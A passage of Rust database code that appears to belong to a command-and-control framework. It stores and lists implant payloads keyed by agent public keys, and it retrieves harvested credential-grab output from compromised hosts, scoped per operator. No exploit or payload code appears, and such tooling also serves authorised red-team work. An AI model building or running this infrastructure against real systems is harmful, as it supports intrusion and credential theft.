    .bind(&payload.name)
    .bind(&payload.config_json)
    .bind(&payload.file_path)
    .bind(payload.file_size)
    .bind(&payload.agent_pubkey)
    .bind(&payload.built_by)
    .bind(&payload.built_at)
    .bind(&payload.status)
    .execute(pool)
    .await?;
    Ok(())
}

pub async fn get_payloads(pool: &PgPool) -> Result<Vec<PayloadRecord>, sqlx::Error> {
    let rows: Vec<(String, String, String, String, i64, String, String, String, String)> =
        sqlx::query_as(
            "SELECT payload_id, name, config_json, file_path, file_size, agent_pubkey, built_by, built_at, status
             FROM payloads ORDER BY built_at DESC",
        )
        .fetch_all(pool)
        .await?;

    Ok(rows
        .into_iter()
        .map(|r| PayloadRecord {
            payload_id: r.0,
            name: r.1,
            config_json: r.2,
            file_path: r.3,
            file_size: r.4,
            agent_pubkey: r.5,
            built_by: r.6,
            built_at: r.7,
            status: r.8,
        })
        .collect())
}

pub async fn get_payload(
    pool: &PgPool,
    payload_id: &str,
) -> Result<Option<PayloadRecord>, sqlx::Error> {
    let row: Option<(String, String, String, String, i64, String, String, String, String)> =
        sqlx::query_as(
            "SELECT payload_id, name, config_json, file_path, file_size, agent_pubkey, built_by, built_at, status
             FROM payloads WHERE payload_id = $1",
        )
        .bind(payload_id)
        .fetch_optional(pool)
        .await?;

    Ok(row.map(|r| PayloadRecord {
        payload_id: r.0,
        name: r.1,
        config_json: r.2,
        file_path: r.3,
        file_size: r.4,
        agent_pubkey: r.5,
        built_by: r.6,
        built_at: r.7,
        status: r.8,
    }))
}

pub async fn delete_payload(
    pool: &PgPool,
    payload_id: &str,
) -> Result<(), sqlx::Error> {
    sqlx::query("DELETE FROM payloads WHERE payload_id = $1")
        .bind(payload_id)
        .execute(pool)
        .await?;
    Ok(())
}

// ============================================================================
// Credentials history
// ============================================================================

/// Fetch successful credential grab results with agent info, scoped by operator.
/// If operator is None, returns all (admin mode).
/// Returns (task_id, agent_id, hostname, username, os_version, output, received_at).
pub async fn get_credential_results(
    pool: &PgPool,
    operator: Option<&str>,
) -> Result<Vec<(String, String, String, String, String, String, String)>, sqlx::Error> {
    let rows: Vec<(String, String, String, String, String, String, String)> = match operator {
        Some(op) => {
            sqlx::query_as(
                "SELECT tr.task_id, tr.agent_id, a.hostname, a.username, a.os_version,
                        tr.output, tr.received_at
                 FROM task_results tr
                 JOIN tasks t ON tr.task_id = t.task_id
                 JOIN agents a ON tr.agent_id = a.agent_id
                 WHERE t.command = 'creds' AND tr.success = 1 AND tr.output != ''
                   AND a.owner = $1
                 ORDER BY tr.received_at DESC"
            )
                .bind(op)
                .fetch_all(pool)
                .await?
        }
        None => {
            sqlx::query_as(
                "SELECT tr.task_id, tr.agent_id, a.hostname, a.username, a.os_version,
                        tr.output, tr.received_at
                 FROM task_results tr
                 JOIN tasks t ON tr.task_id = t.task_id
                 JOIN agents a ON tr.agent_id = a.agent_id
                 WHERE t.command = 'creds' AND tr.success = 1 AND tr.output != ''
                 ORDER BY tr.received_at DESC"
            )
                .fetch_all(pool)
                .await?
        }
    };
    Ok(rows)
}
